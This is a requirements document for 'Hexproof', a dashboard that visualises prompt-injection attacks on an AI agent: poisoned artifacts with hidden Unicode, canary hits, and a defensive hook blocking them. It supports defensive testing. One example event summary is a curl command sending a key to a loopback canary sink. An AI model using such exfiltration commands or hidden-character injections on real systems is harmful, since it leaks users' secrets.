# Requirements Document

## Introduction

The possession dashboard is a static Vite + vanilla TypeScript app in `dashboard/` that reads one file, `results.json`, written by the replay runner. It shows each recorded attack as a card with its class, public source, the poisoned artifact excerpt (hidden Unicode made visible), a POSSESSION METER (the unwarded attempt score, 0 to 100 percent), and the warded replay stamped BLOCKED with the rule id and the stderr reason. A timeline view walks one attack through attack, tool calls, canary hit, ward, and replay BLOCKED. A summary header shows attacks, classes, blocked percent, and benign false positives.

The look is a "Frankenstein lab": spooky but functional. Glitch and possession effects are driven by the real data. The page meets WCAG 2.2 AA contrast, respects `prefers-reduced-motion`, and works with the keyboard. It runs fully offline from `npm run demo`, which builds, replays the corpus through the real hook binary, serves the dashboard on localhost, and prints the URL. A headless smoke script loads the page in the system Chrome and saves screenshots to `docs/screenshots/`.

UI copy may use the Kiroween theme (hexes, wards, possession, cauldron). Code and docs stay plain.

## Glossary

- **results.json**: the file written by the replay runner (`dashboard/public/results.json`).
- **Card**: the per-attack panel.
- **Possession meter**: the visual and textual display of the unwarded score.
- **Warded replay**: the result of replaying the attack through the real ward hook.
- **Stamp**: the BLOCKED or POSSESSED label on the warded replay.
- **Revealed text**: artifact text in which every hidden or control code point is replaced by a visible chip.
- **Timeline**: the ordered stages of one attack: attack, tool calls, canary hit, ward, replay.
- **Effects**: glitch, flicker, and shake animations tied to the data.
- **Hidden code point**: a bidirectional control, a Unicode tag character, a zero-width character, a BOM not at position 0, or another C0/C1 control other than tab and newline.
- **Smoke script**: `scripts/dashboard-smoke.mjs`.

## Requirements

### Requirement 1: Data source and additive results fields

**User Story:** As a dashboard developer, I want the UI to need only `results.json`, so that it has no logic beyond display.

#### Acceptance Criteria

1. THE dashboard SHALL load `./results.json` relative to the page and SHALL read no other data source.
2. THE dashboard SHALL validate the loaded data against the generated `results.schema.json` and SHALL refuse to render data that fails validation.
3. THE replay runner (attack-corpus-replay requirements 8.8 and 8.9) SHALL provide these additive per-attack fields: `vector`, `poisonedArtifact` (`path`, `text`, optional `hiddenChars`), and per event `summary` (a short, scrubbed description such as `shell: curl http://127.0.0.1:8666/?k=...`), `wouldHitSink`, and `ruleId` (parsed from the `HEXPROOF BLOCKED [id]` line, or null).
4. THE extension SHALL keep `schemaVersion` 1, SHALL only add fields, and SHALL be optional for old files: a card with no `poisonedArtifact` SHALL show "no artifact recorded".
5. THE `summary` text SHALL be built from scrubbed corpus data only and SHALL contain no secret-shaped value other than `HEXPROOF_CANARY_` tokens.
6. THE dashboard SHALL treat all string values as untrusted text and SHALL render them only through `textContent`, never as HTML.

### Requirement 2: Summary header

**User Story:** As a judge, I want the headline numbers at the top, so that I can read the result in five seconds.

#### Acceptance Criteria

1. THE header SHALL show: number of attacks, number of attack classes covered out of seven (`n/7`), blocked percent (`blockedCount / attackCount`, rounded to one decimal), and benign false positives (`falsePositiveCount`).
2. THE header SHALL show mean unwarded and mean warded possession.
3. THE header SHALL show the hook's short SHA-256 (first 12 characters), the rule set hash when present, and `generatedAt`.
4. WHEN `falsePositiveCount` is greater than 0 THEN the false-positive figure SHALL be styled as a failure and SHALL include the text "FALSE POSITIVES DETECTED".
5. WHEN `possessedCount` is greater than 0 THEN the header SHALL show a visible warning and the count.
6. WHEN every attack is blocked and false positives are 0 THEN the header SHALL show "ALL WARDS HOLD".
7. EVERY figure SHALL have a text label, not only a color or an icon.

### Requirement 3: Attack cards

**User Story:** As a judge, I want one card per attack with the facts I need, so that I can verify each ward.

#### Acceptance Criteria

1. THE page SHALL render one card per attack, sorted by id.
2. EACH card SHALL show the id, the title, the class (A1 to A7) with its plain-language name, the vector, and a link to the `publicSource` that opens in a new tab with `rel="noopener noreferrer"`.
3. THE public source link text SHALL show the host and path, and the page SHALL NOT load the link.
4. EACH card SHALL show the poisoned artifact excerpt (Requirement 4), the possession meter (Requirement 5), and the warded replay stamp (Requirement 6).
5. EACH card SHALL show the list of recorded events: tool name or kind, summary, whether it is a goal step, and its replay exit code and blocked state.
6. EACH card SHALL be a labelled region (`aria-labelledby` the card title) and SHALL have a stable fragment id equal to the attack id.
7. WHEN the URL fragment equals an attack id THEN the page SHALL scroll to that card and move focus to its heading.

### Requirement 4: Poisoned artifact excerpt with hidden Unicode made visible

**User Story:** As a reviewer, I want to see invisible characters, so that I can understand an A6 attack at a glance.

#### Acceptance Criteria

1. THE excerpt SHALL show the artifact path and the first 20 lines or 2000 characters of `text`, with a "show all" control when truncated.
2. EVERY hidden code point in the excerpt SHALL be replaced by a visible chip showing its `U+XXXX` code and short name (for example `U+202E RLO`, `U+200B ZWSP`, `U+E0041 TAG A`).
3. THE page SHALL NOT insert any raw bidirectional control, tag, or zero-width character into the DOM, so that the page itself cannot be visually reordered by the artifact.
4. THE chip colors SHALL differ by family (bidi, tag, zero-width, other control) and each chip SHALL carry the family name in text or in an accessible name.
5. THE card SHALL show a count of hidden code points per family when any exist.
6. WHEN the artifact has no hidden code point THEN the excerpt SHALL state "no hidden characters".
7. THE excerpt SHALL be keyboard scrollable (`tabindex="0"` on the scroll container) with an accessible name.
8. THE reveal function SHALL treat lone surrogates and invalid input without throwing.

### Requirement 5: Possession meter

**User Story:** As a judge, I want a possession meter, so that I can see how far the attack got before the ward.

#### Acceptance Criteria

1. EACH card SHALL show a meter for the unwarded score (0 to 100 percent) with the text "UNWARDED POSSESSION 100%" style label, and a second, smaller meter for the warded score.
2. THE meter SHALL use `role="meter"` with `aria-valuemin` 0, `aria-valuemax` 100, `aria-valuenow`, and an `aria-label`.
3. THE meter fill length SHALL equal the score, and the numeric value SHALL always be visible as text.
4. THE unwarded meter SHALL show a "canary reached" marker when `sinkReachedUnwarded` is true, and the warded meter SHALL show "no canary contact" when `sinkReachedWarded` is false.
5. THE meter SHALL show the same information with effects disabled.
6. IF a score is outside 0 to 100 or not a number THEN the meter SHALL render as "invalid" and the card SHALL be flagged with a data-error note.

### Requirement 6: Warded replay stamp

**User Story:** As a judge, I want the BLOCKED result stamped on each attack with the reason, so that I can see the ward working.

#### Acceptance Criteria

1. WHEN the attack `verdict` is `BLOCKED` THEN the card SHALL show a stamp with the text `BLOCKED`.
2. WHEN the verdict is `POSSESSED` THEN the card SHALL show a stamp with the text `POSSESSED` styled as a failure.
3. THE stamp area SHALL list, for each goal step, the `ruleId` and the stderr reason line exactly as recorded, as text.
4. THE card SHALL show before and after: unwarded score to warded score, with text such as `100% to 0%`.
5. THE stamp SHALL convey its state with text and shape, not by color alone.
6. THE stamp animation, when effects are on, SHALL play once on first reveal and SHALL NOT loop.

### Requirement 7: Timeline view

**User Story:** As a judge, I want to follow one attack from start to BLOCKED, so that the story is clear.

#### Acceptance Criteria

1. THE page SHALL offer two views, "Cards" and "Timeline", as a tablist (`role="tablist"`, `role="tab"`, `role="tabpanel"`) with arrow-key navigation.
2. THE timeline SHALL show the selected attack's stages in order: ATTACK (artifact path and vector), TOOL CALLS (events with goal steps marked), CANARY HIT (sink reached unwarded, from `wouldHitSink`), WARD (rule id and reason), REPLAY (BLOCKED or POSSESSED with the exit codes).
3. THE timeline SHALL show two lanes: unwarded and warded. THE unwarded lane SHALL show what was attempted. THE warded lane SHALL show which step the ward stopped.
4. THE page SHALL provide an attack selector (a labelled `select`) for the timeline, defaulting to the first attack, and the selection SHALL be reflected in the URL fragment.
5. THE timeline SHALL be an ordered list (`ol`) so that screen readers announce the order.
6. THE timeline stages SHALL be navigable with the keyboard, and each stage SHALL have an accessible name.
7. WHEN a stage has no data (for example no canary contact) THEN it SHALL state that explicitly instead of being empty.

### Requirement 8: Filtering and navigation

**User Story:** As a user, I want to focus on one class, so that I can compare variants.

#### Acceptance Criteria

1. THE page SHALL provide class filter toggles A1 to A7 and "All", as buttons with `aria-pressed`.
2. THE filter SHALL hide cards of other classes and SHALL announce the number of shown attacks in an `aria-live="polite"` region.
3. THE filter state SHALL be reflected in the URL fragment or query so that a link reproduces it.
4. THE page SHALL provide a skip link to the main content as the first focusable element.
5. EVERY interactive element SHALL be reachable by Tab in a logical order and operable with Enter or Space.

### Requirement 9: Theme and data-driven effects

**User Story:** As a judge, I want a memorable look that still tells the truth, so that the demo is fun and credible.

#### Acceptance Criteria

1. THE theme SHALL use a dark "lab" palette with a limited accent set, system fonts only, and no web font, image, or script from any external host.
2. WHEN effects are on THEN the glitch intensity of a card's title and meter SHALL scale with its unwarded score (for example `--possession` from 0 to 1) and SHALL be absent when the score is 0.
3. WHEN effects are on THEN the warded section SHALL show a calm "sealed" state with no glitch for a BLOCKED attack, and a persistent glitch for a POSSESSED attack.
4. THE page SHALL NOT use flashing faster than 3 times per second, and no single effect SHALL cover more than a small area.
5. WHEN the user prefers reduced motion (`prefers-reduced-motion: reduce`) THEN the page SHALL disable all animation and transitions that convey motion, and SHALL show the state by static styles.
6. THE page SHALL provide an "Effects" toggle button (`aria-pressed`) that turns effects off, and SHALL remember the choice only for the page session.
7. THE effects SHALL never change text content, order, or the numbers shown.
8. THE theme tokens SHALL be defined in one module (`theme.ts`) and mirrored as CSS custom properties.

### Requirement 10: Accessibility

**User Story:** As a user with a disability, I want the dashboard usable, so that the results are available to everyone.

#### Acceptance Criteria

1. EVERY text and its background SHALL have a contrast ratio of at least 4.5:1, or 3:1 for large text (at least 24 px, or 18.66 px bold), and EVERY non-text UI component and focus indicator SHALL have at least 3:1 against adjacent colors.
2. THE contrast of every foreground and background pair in `theme.ts` SHALL be checked by a unit test that computes WCAG relative luminance.
3. EVERY interactive element SHALL show a visible focus indicator at least 2 px thick, with no `outline: none` without a replacement.
4. THE page SHALL use semantic landmarks (`header`, `nav`, `main`, `section`), one `h1`, and a logical heading order.
5. THE page SHALL be usable at 200% zoom and at a 320 px viewport width without horizontal scrolling for the main content.
6. THE page SHALL NOT use color alone to convey blocked, possessed, or hidden-character families.
7. THE page SHALL set the `lang` attribute and a descriptive `title`.
8. THE smoke script SHALL check landmarks, a single `h1`, names on all buttons and the select, and the presence of the skip link.

### Requirement 11: Offline and safe by construction

**User Story:** As a security reviewer, I want the dashboard to load nothing from outside, so that a poisoned artifact cannot affect the viewer.

#### Acceptance Criteria

1. THE built page SHALL make no network request other than to its own origin, and the smoke script SHALL fail if any other request is attempted.
2. THE page SHALL include a Content-Security-Policy `<meta>` tag with `default-src 'self'`, `script-src 'self'`, `style-src 'self'`, `img-src 'self' data:`, `connect-src 'self'`, `object-src 'none'`, and `base-uri 'none'`.
3. THE page SHALL use no `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, or `new Function`, and a lint rule or test SHALL enforce this for `dashboard/src/`.
4. THE page SHALL render artifact text, stderr, and summaries only as text nodes.
5. THE local server SHALL bind to `127.0.0.1` only, serve only files under `dashboard/dist`, reject path traversal, and send `Cache-Control: no-store`.
6. THE dashboard SHALL add no runtime dependency (Vite and TypeScript are build-time only).

### Requirement 12: One-command demo

**User Story:** As a judge, I want one command that shows everything, so that I can verify the project quickly.

#### Acceptance Criteria

1. WHEN a user runs `npm run demo` after `npm ci` THEN the system SHALL build the hook bundle, replay the corpus through the real hook binary (writing `dashboard/public/results.json`), build the dashboard, start a static server on `127.0.0.1`, and print the URL.
2. THE demo SHALL print the replay summary table (from the attack-corpus-replay spec) before the URL.
3. THE demo SHALL pick port 4173 by default and the next free port up to 4190 when busy, and SHALL print the chosen URL as `Dashboard: http://127.0.0.1:<port>/`.
4. THE demo SHALL require no Kiro login, no AWS account, no environment variables, and no network.
5. IF the replay reports a possessed attack or a benign false positive THEN the demo SHALL still build and serve the dashboard (so the failure is visible), print the failure, and exit non-zero when the server stops or when `--no-serve` is used.
6. THE demo SHALL support `--no-serve` (build and replay only) and `--port <n>`.
7. THE demo SHALL stop the server on SIGINT and exit cleanly.

### Requirement 13: Headless smoke script and screenshots

**User Story:** As a maintainer, I want an automated browser check, so that the page is verified and the screenshots are reproducible.

#### Acceptance Criteria

1. THE project SHALL provide `npm run dashboard:smoke` running `scripts/dashboard-smoke.mjs`, which uses `puppeteer-core` and the system Chrome (default `/usr/bin/google-chrome`, override `HEXPROOF_CHROME`) and downloads no browser.
2. THE smoke script SHALL start the static server on an ephemeral loopback port, load the page, and fail on any console error, page error, failed request, or request to a non-loopback host.
3. THE smoke script SHALL assert that: the summary numbers equal values computed from `results.json`; every attack has a card with a stamp matching its verdict; every `BLOCKED` card shows a rule id; the possession meters have `aria-valuenow` equal to the scores; the false-positive figure equals `falsePositiveCount`; and a hidden-character chip appears on every A6 card.
4. THE smoke script SHALL save screenshots to `docs/screenshots/`: `01-overview.png` (desktop 1440 by 900, cards), `02-card-a6-hidden-unicode.png` (the A6 card), `03-timeline.png`, `04-mobile.png` (390 by 844), and `05-reduced-motion.png` (with `prefers-reduced-motion: reduce` emulated).
5. THE smoke script SHALL exercise keyboard navigation: Tab from the page start reaches the skip link first, the class filter changes with Enter, and the tablist switches views with arrow keys.
6. THE smoke script SHALL verify that, under emulated reduced motion, no element has a running CSS animation (`document.getAnimations()` returns none).
7. IF Chrome is not found THEN the script SHALL exit with code 2 and a message naming the path and `HEXPROOF_CHROME`, and SHALL NOT report success.
8. THE smoke script SHALL NOT be part of `npm test`, because it needs a browser, and SHALL be documented in the README.
9. THE screenshots SHALL contain only scrubbed corpus data.

### Requirement 14: Empty and error states

**User Story:** As a user, I want clear messages when data is missing, so that I know what to run.

#### Acceptance Criteria

1. IF `results.json` is missing or fails to load THEN the page SHALL show an error panel saying to run `npm run demo`, with `role="alert"`.
2. IF `results.json` fails schema validation THEN the page SHALL show each failing field, and SHALL render nothing else from the file.
3. IF `attacks` is empty THEN the page SHALL show "no attacks recorded" and the header with zeros.
4. IF an attack has an unknown class or a malformed event THEN the page SHALL render that card as "invalid data" with the attack id, and SHALL render the others.
5. THE page SHALL never display `NaN`, `undefined`, or `null` as a value.
